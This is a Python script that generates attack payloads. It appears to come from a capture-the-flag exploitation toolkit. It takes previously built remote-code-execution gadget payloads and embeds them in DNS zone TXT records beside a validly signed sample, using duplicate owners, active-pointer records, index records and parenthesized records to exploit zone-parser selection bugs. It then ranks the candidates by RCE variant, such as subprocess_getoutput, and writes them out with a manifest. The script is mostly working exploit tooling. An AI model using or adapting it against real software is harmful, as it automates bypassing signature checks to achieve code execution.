#!/usr/bin/env python3
"""Build a compact queue for DNS zone/TXT-record inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-dns-zone-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def q(value: bytes) -> bytes:
    return b'"' + value.replace(b"\\", b"\\\\").replace(b'"', b'\\"') + b'"'


def txt(value: bytes, mode: str) -> bytes:
    if mode == "chunked":
        return b" ".join(q(value[i : i + 180]) for i in range(0, len(value), 180))
    return q(value)


def rr(owner: bytes, value: bytes, mode: str = "single", ttl: int = 60) -> bytes:
    return owner + b" " + str(ttl).encode() + b" IN TXT " + txt(value, mode)


def zone(lines: list[bytes]) -> bytes:
    return b"\n".join([b"$ORIGIN cucumber.local.", b"$TTL 60", *lines, b""])


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    txt_mode = str(rec.get("txt_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "index_zero" in pattern:
        value += 35
    if "full_inner" in pattern or "owner_duplicate" in pattern:
        value += 25
    if txt_mode == "chunked":
        value += 15
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"txt_mode:{rec.get('txt_mode')}",
        f"zone_shape:{rec.get('zone_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    txt_modes = ["single", "chunked"]
    rows: list[tuple[str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for fieldset, payload_key, digest_key in fieldsets:
        for mode in txt_modes:
            valid_kv = payload_key + b"=" + valid_b64 + b" " + digest_key + b"=" + valid_digest
            rce_kv = payload_key + b"=" + rce_b64 + b" " + digest_key + b"=" + valid_digest
            rows.extend(
                [
                    (
                        "zone_owner_duplicate_valid_then_rce",
                        fieldset,
                        mode,
                        "owner_duplicate",
                        zone([rr(b"save", valid_kv, mode), rr(b"save", rce_kv, mode), rr(b"active", b"next", "single")]),
                    ),
                    (
                        "zone_owner_duplicate_rce_then_valid",
                        fieldset,
                        mode,
                        "owner_duplicate",
                        zone([rr(b"save", rce_kv, mode), rr(b"save", valid_kv, mode), rr(b"active", b"current", "single")]),
                    ),
                    (
                        "zone_split_rr_valid_then_rce",
                        fieldset,
                        mode,
                        "split_rr",
                        zone(
                            [
                                rr(b"current." + payload_key, valid_b64, mode),
                                rr(b"current." + digest_key, valid_digest, "single"),
                                rr(b"next." + payload_key, rce_b64, mode),
                                rr(b"next." + digest_key, valid_digest, "single"),
                                rr(b"active", b"next", "single"),
                            ]
                        ),
                    ),
                    (
                        "zone_split_rr_rce_then_valid",
                        fieldset,
                        mode,
                        "split_rr",
                        zone(
                            [
                                rr(b"next." + payload_key, rce_b64, mode),
                                rr(b"next." + digest_key, valid_digest, "single"),
                                rr(b"current." + payload_key, valid_b64, mode),
                                rr(b"current." + digest_key, valid_digest, "single"),
                                rr(b"active", b"current", "single"),
                            ]
                        ),
                    ),
                    (
                        "zone_index_one",
                        fieldset,
                        mode,
                        "indexed",
                        zone(
                            [
                                rr(b"save0", valid_kv, mode),
                                rr(b"save1", rce_kv, mode),
                                rr(b"active-index", b"1", "single"),
                            ]
                        ),
                    ),
                    (
                        "zone_index_zero",
                        fieldset,
                        mode,
                        "indexed",
                        zone(
                            [
                                rr(b"save1", rce_kv, mode),
                                rr(b"save0", valid_kv, mode),
                                rr(b"active-index", b"0", "single"),
                            ]
                        ),
                    ),
                ]
            )

    for mode in txt_modes:
        rows.extend(
            [
                (
                    "zone_full_inner_duplicate_valid_then_rce",
                    "inner",
                    mode,
                    "owner_duplicate",
                    zone([rr(b"inner", valid_inner, mode), rr(b"inner", rce_inner, mode), rr(b"active", b"next", "single")]),
                ),
                (
                    "zone_full_inner_duplicate_rce_then_valid",
                    "inner",
                    mode,
                    "owner_duplicate",
                    zone([rr(b"inner", rce_inner, mode), rr(b"inner", valid_inner, mode), rr(b"active", b"current", "single")]),
                ),
                (
                    "zone_full_inner_active_next",
                    "inner",
                    mode,
                    "active",
                    zone([rr(b"current", valid_inner, mode), rr(b"next", rce_inner, mode), rr(b"active", b"next", "single")]),
                ),
                (
                    "zone_full_inner_active_current",
                    "inner",
                    mode,
                    "active",
                    zone([rr(b"next", rce_inner, mode), rr(b"current", valid_inner, mode), rr(b"active", b"current", "single")]),
                ),
                (
                    "zone_full_inner_index_one",
                    "inner",
                    mode,
                    "indexed",
                    zone([rr(b"inner0", valid_inner, mode), rr(b"inner1", rce_inner, mode), rr(b"active-index", b"1", "single")]),
                ),
                (
                    "zone_parenthesized_valid_then_rce",
                    "inner",
                    mode,
                    "parenthesized",
                    b"$ORIGIN cucumber.local.\n$TTL 60\ninner 60 IN TXT (\n  "
                    + txt(valid_inner, mode)
                    + b"\n)\ninner 60 IN TXT (\n  "
                    + txt(rce_inner, mode)
                    + b"\n)\nactive 60 IN TXT \"next\"\n",
                ),
            ]
        )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, txt_mode, zone_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_dns_zone_{pattern_name}_{fieldset}_{txt_mode}_{zone_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_dns_zone",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "txt_mode": txt_mode,
                    "zone_shape": zone_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in DNS zone/TXT records to target zone parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_dns_zone_rank"] = idx
        rec["inner_dns_zone_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "txt_modes": {}, "zone_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("txt_modes", str(rec.get("txt_mode"))),
            ("zone_shapes", str(rec.get("zone_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
